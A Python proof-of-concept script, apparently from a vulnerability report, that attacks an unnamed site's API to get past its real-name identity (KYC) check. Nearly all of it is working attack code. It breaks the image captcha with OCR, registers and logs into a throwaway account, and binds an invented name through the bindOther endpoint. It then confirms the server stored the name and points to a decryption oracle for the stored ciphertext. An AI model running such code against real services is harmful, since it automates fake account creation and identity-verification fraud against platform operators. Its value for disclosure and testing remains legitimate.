#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
会员实名绑定绕过：/site/api/v1/user/member/bindOther 对任意虚构姓名形式化通过
（KYC 前置门解除 / business-logic）

前置：
  - pip install requests ddddocr cryptography
  - 站点 RSA 公钥 pub.pem（前端 bundle 里的公钥，与注册/登录 xs_sn 同一把）
  - 目标站点公共头：X-API-SITE / X-API-XXX / X-API-CLIENT；
    X-API-HACK-XXXXX 由前端 cli.py sig() 生成，抓包抄一次或按 bundle 复算

流程：图片码 → 注册 → 登录拿 token → bindOther(假姓名) → 回读 member/info
"""

import base64
import hashlib
import random
import string
import sys
import time

import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

BASE = "https://<TARGET>"
SITE_ID = "<X-API-SITE>"
XXX = "<X-API-XXX>"          # 前端硬编码
HACK = "<X-API-HACK-XXXXX>"  # 前端 sig()，抓包抄
PUB_PEM = "pub.pem"
ICODE = "<iCode>"


def rsa_oaep_b64(text: str, pub_pem: str = PUB_PEM) -> str:
    """站点公钥 + RSA-OAEP(MGF1-SHA1) + SHA-256 → base64"""
    with open(pub_pem, "rb") as f:
        pub = serialization.load_pem_public_key(f.read())
    ct = pub.encrypt(
        text.encode(),
        padding.OAEP(
            mgf=padding.MGF1(algorithm=hashes.SHA1()),
            algorithm=hashes.SHA256(),
            label=None,
        ),
    )
    return base64.b64encode(ct).decode()


def headers(token: str = "") -> dict:
    h = {
        "X-API-SITE": SITE_ID,
        "X-API-XXX": XXX,
        "X-API-HACK-XXXXX": HACK,
        "X-API-CLIENT": "web",
        "Content-Type": "application/json",
        "Origin": BASE,
        "Referer": BASE + "/",
    }
    if token:
        h["X-API-TOKEN"] = token
    return h


def post(path: str, body: dict, token: str = "", timeout=20):
    r = requests.post(BASE.rstrip("/") + path, json=body,
                      headers=headers(token), timeout=timeout)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"_raw": r.text[:300]}


def step_register(username: str, password_md5: str, pub_pem: str = PUB_PEM) -> dict:
    """图片码 → OCR → 注册（仅需图片码，无手机/邮箱）"""
    import ddddocr

    st, j = post("/site/api/v1/user/register/defaultKaptcha", {})
    assert st == 200 and j.get("status_code") == 6000, (st, j)
    code_id = j["data"]["x-code"]
    b64 = j["data"]["image"].split(",", 1)[1]
    with open("kaptcha.png", "wb") as f:
        f.write(base64.b64decode(b64))
    ocr = ddddocr.DdddOcr(show_ad=False)
    code = ocr.classification(open("kaptcha.png", "rb").read())
    print("[*] kaptcha codeId=%s ocr=%r" % (code_id, code))

    body = {
        "name": username,
        "xs_sn": rsa_oaep_b64(username, pub_pem),
        "password": password_md5,
        "secondPassword": password_md5,
        "kaptchcate": 1,
        "codeId": code_id,
        "code": code,
        "domain": BASE + "/",
        "rCode": "",
        "iCode": ICODE,
        "version": "1.0",
    }
    st, j = post("/site/api/v1/user/register", body)
    print("[*] register ->", st, j)
    return j


def step_login(username: str, password_md5: str, pub_pem: str = PUB_PEM) -> str:
    body = {
        "name": username,
        "xs_sn": rsa_oaep_b64(username, pub_pem),
        "password": password_md5,
        "kaptchcate": 1,
        "version": "1.0",
    }
    st, j = post("/site/api/v1/user/login", body)
    print("[*] login ->", st, j.get("status_code"), j.get("message"))
    tok = (j.get("data") or {}).get("token") or j.get("token")
    return tok or ""


def main():
    name = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))
    pwd = hashlib.md5(b"Passw0rd!2026").hexdigest()

    step_register(name, pwd)
    time.sleep(3)
    token = step_login(name, pwd)
    time.sleep(3)

    # ---- 关键一步：任意虚构姓名 ----
    fake_realname = "王测试"          # 随口编的，无任何真实性依据
    xs_s1 = rsa_oaep_b64(fake_realname)
    st, j = post("/site/api/v1/user/member/bindOther",
                 {"realName": fake_realname, "xs_s1": xs_s1}, token)
    print("[1] bindOther ->", st, j)
    time.sleep(3)

    # ---- 回读：证明服务端已落库 ----
    st, j = post("/site/api/v1/user/member/info", {}, token)
    d = j.get("data") or {}
    print("[2] member/info ->", st,
          "bindRealName=%s realName=%s validation1=%s"
          % (d.get("bindRealName"), d.get("realName"),
             d.get("output encoding validation1")))
    time.sleep(3)

    # ---- 重放：6008 证明一次性写入，排除前端假成功 ----
    st, j = post("/site/api/v1/user/member/bindOther",
                 {"realName": fake_realname, "xs_s1": xs_s1}, token)
    print("[3] replay bindOther ->", st, j)
    print("""
判据：
  6000 + bindRealName=true      -> 假姓名已被服务端接受并生效
  重放回 6008「姓名已绑定」      -> 服务端状态机已落库，一次性写入
  validation1 是实名密文         -> 可用同站 singleDataDecryption oracle 解出明文
""")


if __name__ == "__main__":
    main()
